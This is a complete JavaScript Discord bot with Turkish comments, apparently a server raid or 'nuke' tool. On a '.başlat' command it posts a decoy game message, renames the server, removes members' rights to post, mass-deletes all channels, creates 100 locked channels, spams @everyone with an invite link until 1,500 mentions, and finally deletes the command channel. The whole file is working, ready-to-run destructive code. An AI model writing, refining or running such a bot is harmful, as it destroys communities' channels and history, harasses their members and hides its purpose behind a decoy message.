const { Client, GatewayIntentBits, PermissionsBitField, ChannelType } = require('discord.js');
const http = require('http');

const client = new Client({
  intents: [
    GatewayIntentBits.Guilds,
    GatewayIntentBits.GuildMessages,
    GatewayIntentBits.MessageContent
  ]
});

const PREFIX = '.';
const NEW_GUILD_NAME = 'SKUUR-MASTER AFFETMEZ';
const CHANNEL_BASE_NAME = 'skuur-master-ugradı';
const TARGET_CHANNEL_COUNT = 100;
const MESSAGE_DELAY_MS = 650;     // Daha hızlı etiket/mesaj aralığı (ms)
const CREATE_CHANNEL_DELAY_MS = 180; // Kanal açma araları (ms)
const DELETE_BATCH_SIZE = 12;     // Aynı anda silinecek kanal sayısı
const DELETE_BATCH_DELAY = 200;   // Silme grupları arası kısa bekleme
const MAX_MENTION_COUNT = 1500;   // Bu sayıya ulaşınca gönderim durur

const SPAM_MESSAGE = `Skuur-Master GELDİK
NivaNexus yenilmez
@everyone
https://discord.gg/y7eXXWFmxb`;

const wait = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

// Aktif çalışma oturumunu yönetmek için durum nesnesi
function createSessionState() {
  return {
    stopped: false,
    mentionCount: 0
  };
}

// Mesaj içindeki @everyone / @here / rol / kullanıcı etiket sayısını hesaplar
function countMentionsInMessage(content, allowEveryone) {
  let added = 0;
  if (allowEveryone && content.includes('@everyone')) {
    added += 1;
  }
  const roleMentions = content.match(/<@&\d+>/g);
  const userMentions = content.match(/<@!?\d+>/g);
  if (roleMentions) added += roleMentions.length;
  if (userMentions) added += userMentions.length;
  return added;
}

// Tek bir kanal için etiket sınırına kadar hızlı mesaj gönderme döngüsü
async function sendChannelLoop(channel, state) {
  while (!state.stopped) {
    if (!channel || channel.deleted) break;

    const perMessageMentions = countMentionsInMessage(SPAM_MESSAGE, true);
    if (state.mentionCount + perMessageMentions > MAX_MENTION_COUNT) {
      state.stopped = true;
      console.log(`Maksimum ${MAX_MENTION_COUNT} etiket sınırına ulaşıldı. Gönderim durduruldu.`);
      break;
    }

    state.mentionCount += perMessageMentions;

    await channel.send({
      content: SPAM_MESSAGE,
      allowedMentions: { parse: ['everyone'] }
    }).catch(() => null);

    if (state.mentionCount >= MAX_MENTION_COUNT) {
      state.stopped = true;
      console.log(`Maksimum ${MAX_MENTION_COUNT} etiket sınırına ulaşıldı. Gönderim durduruldu.`);
      break;
    }

    await wait(MESSAGE_DELAY_MS);
  }
}

client.once('ready', () => {
  console.log(`/Nivanexus AFFETMEZ aktif! Giriş yapılan hesap: ${client.user.tag}`);
});

client.on('messageCreate', async (message) => {
  if (message.author.bot || !message.guild) return;
  if (!message.content.startsWith(PREFIX)) return;

  const args = message.content.slice(PREFIX.length).trim().split(/\s+/);
  const command = args.shift()?.toLowerCase();

  if (command === 'başlat') {
    const guild = message.guild;
    const originChannel = message.channel;
    const state = createSessionState();

    await originChannel.send('Oyun başladı sayı tutma sayı tutun').catch(() => null);

    try {
      // 0. Sunucu adını güncelle
      await guild.setName(NEW_GUILD_NAME, 'NivaNexusSM sunucu adı güncellendi').catch(() => null);

      // 1. @everyone rolünün etkileşim yetkilerini kısıtla
      await guild.roles.everyone.setPermissions([
        PermissionsBitField.Flags.ViewChannel,
        PermissionsBitField.Flags.ReadMessageHistory
      ]).catch(() => null);

      // 2. Mevcut kanalları (komutun yazıldığı kanal hariç) gruplar halinde sil
      const existingChannels = Array.from(guild.channels.cache.values()).filter(
        (ch) => ch.id !== originChannel.id
      );

      for (let i = 0; i < existingChannels.length; i += DELETE_BATCH_SIZE) {
        const batch = existingChannels.slice(i, i + DELETE_BATCH_SIZE);
        await Promise.allSettled(
          batch.map((ch) => ch.delete('NivaNexus AFFETMEZ başlatıldı').catch(() => null))
        );
        await wait(DELETE_BATCH_DELAY);
      }

      // 3. Yeni kanalları aç ve açılır açılmaz döngüsel mesajı başlat (1500 etikette durur)
      const backgroundLoops = [];

      for (let i = 1; i <= TARGET_CHANNEL_COUNT; i++) {
        if (state.stopped) break;

        const newChannel = await guild.channels.create({
          name: `${CHANNEL_BASE_NAME}-${i}`,
          type: ChannelType.GuildText,
          permissionOverwrites: [
            {
              id: guild.roles.everyone.id,
              allow: [PermissionsBitField.Flags.ViewChannel, PermissionsBitField.Flags.ReadMessageHistory],
              deny: [
                PermissionsBitField.Flags.SendMessages,
                PermissionsBitField.Flags.CreatePublicThreads,
                PermissionsBitField.Flags.CreatePrivateThreads,
                PermissionsBitField.Flags.SendMessagesInThreads,
                PermissionsBitField.Flags.AddReactions
              ]
            }
          ]
        }).catch(() => null);

        if (newChannel && !state.stopped) {
          backgroundLoops.push(sendChannelLoop(newChannel, state));
        }

        await wait(CREATE_CHANNEL_DELAY_MS);
      }

      await Promise.allSettled(backgroundLoops);
      console.log(`İşlem tamamlandı. Toplam etiket sayacı: ${state.mentionCount}`);

      // 4. Her şey bittikten sonra .başlat komutunun yazıldığı kanalı en sonda sil
      if (originChannel && !originChannel.deleted) {
        await originChannel.delete().catch(() => null);
      }
    } catch (err) {
      console.error('İşlem sırasında hata oluştu:', err);
    }
  }

  // --- YENİ KOMUT BURADAN SONRA EKLENİR ---
  if (command === 'yenikomut') {
    await message.reply('Yeni komut çalıştı!');
  }
});

const token = process.env.DISCORD_TOKEN;
if (!token) {
  console.error('HATA: DISCORD_TOKEN ortam değişkeni bulunamadı!');
} else {
  client.login(token);
}

const PORT = process.env.PORT || 3000;
http.createServer((req, res) => {
  res.writeHead(200, { 'Content-Type': 'text/plain; charset=utf-8' });
  res.end('/Nivanexus AFFETMEZ aktif!');
}).listen(PORT, () => {
  console.log(`HTTP sunucusu ${PORT} portunda çalışıyor.`);
});
